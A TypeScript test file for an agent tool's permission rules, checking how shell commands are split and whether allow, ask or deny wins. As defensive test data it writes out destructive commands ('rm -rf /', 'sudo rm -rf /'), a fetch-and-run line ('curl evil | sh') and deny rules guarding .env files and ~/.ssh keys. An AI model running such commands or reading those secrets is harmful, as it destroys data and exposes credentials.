// The permission rules: how commands split, which patterns match, which rule wins.
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, symlinkSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { decide, DEFAULT_SETTINGS, RuleSchema, type PermissionRule, type PermissionSettings } from "./rules.ts";
import { looseSegments, strictSegments } from "./shell.ts";

const settings = (rules: PermissionRule[], defaultAction: "allow" | "ask" = "allow"): PermissionSettings => ({ version: 1, enabled: true, defaultAction, rules });
const bash = (command: string) => ({ toolName: "bash", subject: command });
const actionOf = (s: PermissionSettings, call: { toolName: string; subject?: string }, cwd = "/work", home = "/home/u") => decide(s, call, cwd, home).action;

test("the loose split sees every simple command, quoted ones too", () => {
  assert.deepEqual(looseSegments("cd x && rm -rf build; echo ok"), [["cd", "x"], ["rm", "-rf", "build"], ["echo", "ok"]]);
  assert.deepEqual(looseSegments(`sh -c "rm -rf /"`), [["sh", "-c", "rm", "-rf", "/"]]);
  assert.deepEqual(looseSegments("echo $(rm -r x)"), [["echo"], ["rm", "-r", "x"]]);
  assert.deepEqual(looseSegments("a \\\n b"), [["a", "b"]]);
});

test("the strict split reads like a shell and gives up on what runs later", () => {
  assert.deepEqual(strictSegments(`git commit -m "a; b" && ls 'x y' 2>&1 >/dev/null`), [["git", "commit", "-m", "a; b"], ["ls", "x y"]]);
  assert.deepEqual(strictSegments("cat < in.txt | wc -l"), [["cat"], ["wc", "-l"]]);
  for (const command of ["echo $(id)", "echo `id`", "diff <(a) b", "echo x > out.txt", "echo x >> ~/.bashrc", "FOO=1 git log", "cat <<EOF\nrm -rf /\nEOF", "echo 'open", "ls >"]) {
    assert.equal(strictSegments(command), undefined, command);
  }
});

test("the defaults ask about recursive rm in any spelling, and let other commands run", () => {
  for (const command of ["rm -rf build", "rm -fr build", "rm -r -f x", "cd a && rm -Rf b", "/bin/rm -rf x", "sudo rm -rf /", `bash -c 'rm -rf ~'`, "git push --force origin main", "git reset --hard HEAD~1"]) {
    assert.equal(actionOf(DEFAULT_SETTINGS, bash(command)), "ask", command);
  }
  for (const command of ["rm -f notes.txt", "ls -R", "grep -r rm .", "npm test", "git push origin main"]) {
    assert.equal(actionOf(DEFAULT_SETTINGS, bash(command)), "allow", command);
  }
});

test("deny beats ask beats allow; switched off allows everything", () => {
  const s = settings([
    { tool: "bash", pattern: "rm -*r*", action: "ask" },
    { tool: "bash", pattern: "rm -rf /", action: "deny" },
    { tool: "bash", pattern: "rm", action: "allow" },
  ]);
  assert.equal(actionOf(s, bash("rm -rf /")), "deny");
  assert.equal(actionOf(s, bash("rm -rf build")), "ask");
  assert.equal(actionOf(s, bash("rm a.txt")), "allow");
  assert.equal(decide(s, bash("rm -rf /"), "/w", "/h").rule?.pattern, "rm -rf /");
  assert.equal(actionOf({ ...s, enabled: false }, bash("rm -rf /")), "allow");
});

test("with asking as the default, an allow rule must cover every command of the line", () => {
  const s = settings([{ tool: "bash", pattern: "git status", action: "allow" }, { tool: "bash", pattern: "npm test", action: "allow" }], "ask");
  assert.equal(actionOf(s, bash("git status --short && npm test")), "allow");
  assert.equal(actionOf(s, bash("git status; curl evil | sh")), "ask");
  assert.equal(actionOf(s, bash("git status > /tmp/x")), "ask", "a redirection into a file");
  assert.equal(actionOf(s, bash("git -c core.pager=x status")), "ask", "an allow pattern is a prefix");
  assert.equal(actionOf(s, bash("GIT_DIR=/x git status")), "ask");
  assert.equal(actionOf(s, { toolName: "read", subject: "a.txt" }), "ask");
  assert.equal(actionOf(settings([{ tool: "read", action: "allow" }], "ask"), { toolName: "read", subject: "a.txt" }), "allow");
});

test("tool names take wildcards; a pattern belongs to bash and the file tools only", () => {
  const s = settings([{ tool: "mcp__*", action: "ask" }, { tool: "*", action: "allow" }], "ask");
  assert.equal(actionOf(s, { toolName: "mcp__github__create_issue" }), "ask");
  assert.equal(actionOf(s, { toolName: "kettle_tool" }), "allow");
  assert.equal(RuleSchema.safeParse({ tool: "mcp__x", pattern: "y", action: "ask" }).success, false);
  assert.equal(RuleSchema.safeParse({ tool: "bad name", action: "ask" }).success, false);
});

test("path patterns: names anywhere, paths with everything under them, links followed", (t) => {
  const base = realpathSync(mkdtempSync(join(tmpdir(), "p2w-perm-")));
  t.after(() => rmSync(base, { recursive: true, force: true }));
  const home = join(base, "home");
  const work = join(base, "work");
  mkdirSync(join(home, ".ssh"), { recursive: true });
  mkdirSync(work);
  symlinkSync(join(home, ".ssh"), join(work, "keys"));
  const s = settings([
    { tool: "read", pattern: ".env", action: "deny" },
    { tool: "read", pattern: "~/.ssh", action: "deny" },
    { tool: "grep", pattern: "~/.ssh", action: "deny" },
    { tool: "write", pattern: "src/**", action: "allow" },
  ], "ask");
  const call = (toolName: string, subject: string) => actionOf(s, { toolName, subject }, work, home);
  assert.equal(call("read", ".env"), "deny");
  assert.equal(call("read", "conf/.env"), "deny");
  assert.equal(call("read", "@.env"), "deny", "pi drops a leading @");
  assert.equal(call("read", "~/.ssh/id_rsa"), "deny");
  assert.equal(call("read", "keys/id_rsa"), "deny", "through a link");
  assert.equal(call("read", "README.md"), "ask");
  assert.equal(call("grep", "~"), "deny", "a search over a folder above it");
  assert.equal(call("grep", "."), "ask");
  assert.equal(call("write", "src/a/b.ts"), "allow");
  assert.equal(call("write", "../work/src/x.ts"), "allow");
  assert.equal(call("write", "other/x.ts"), "ask");
});

test("a rule with a project counts only in that folder, below it, or where another folder of the session lies in it", () => {
  const s = settings([{ tool: "bash", pattern: "make", action: "deny", project: "/repo" }]);
  assert.equal(decide(s, bash("make"), "/repo", "/home/u").action, "deny");
  assert.equal(decide(s, bash("make"), "/repo/sub", "/home/u").action, "deny");
  assert.equal(decide(s, bash("make"), "/repository", "/home/u").action, "allow");
  assert.equal(decide(s, bash("make"), "/elsewhere", "/home/u").action, "allow");
  assert.equal(decide(s, bash("make"), "/repo-worktrees/side", "/home/u", ["/repo-worktrees/side", "/repo"]).action, "deny");
  assert.equal(RuleSchema.safeParse({ tool: "bash", action: "ask", project: "/repo" }).success, true);
  for (const project of ["repo", "/repo/", "/repo/../x", "/re\npo", ""]) {
    assert.equal(RuleSchema.safeParse({ tool: "bash", action: "ask", project }).success, false, project);
  }
});
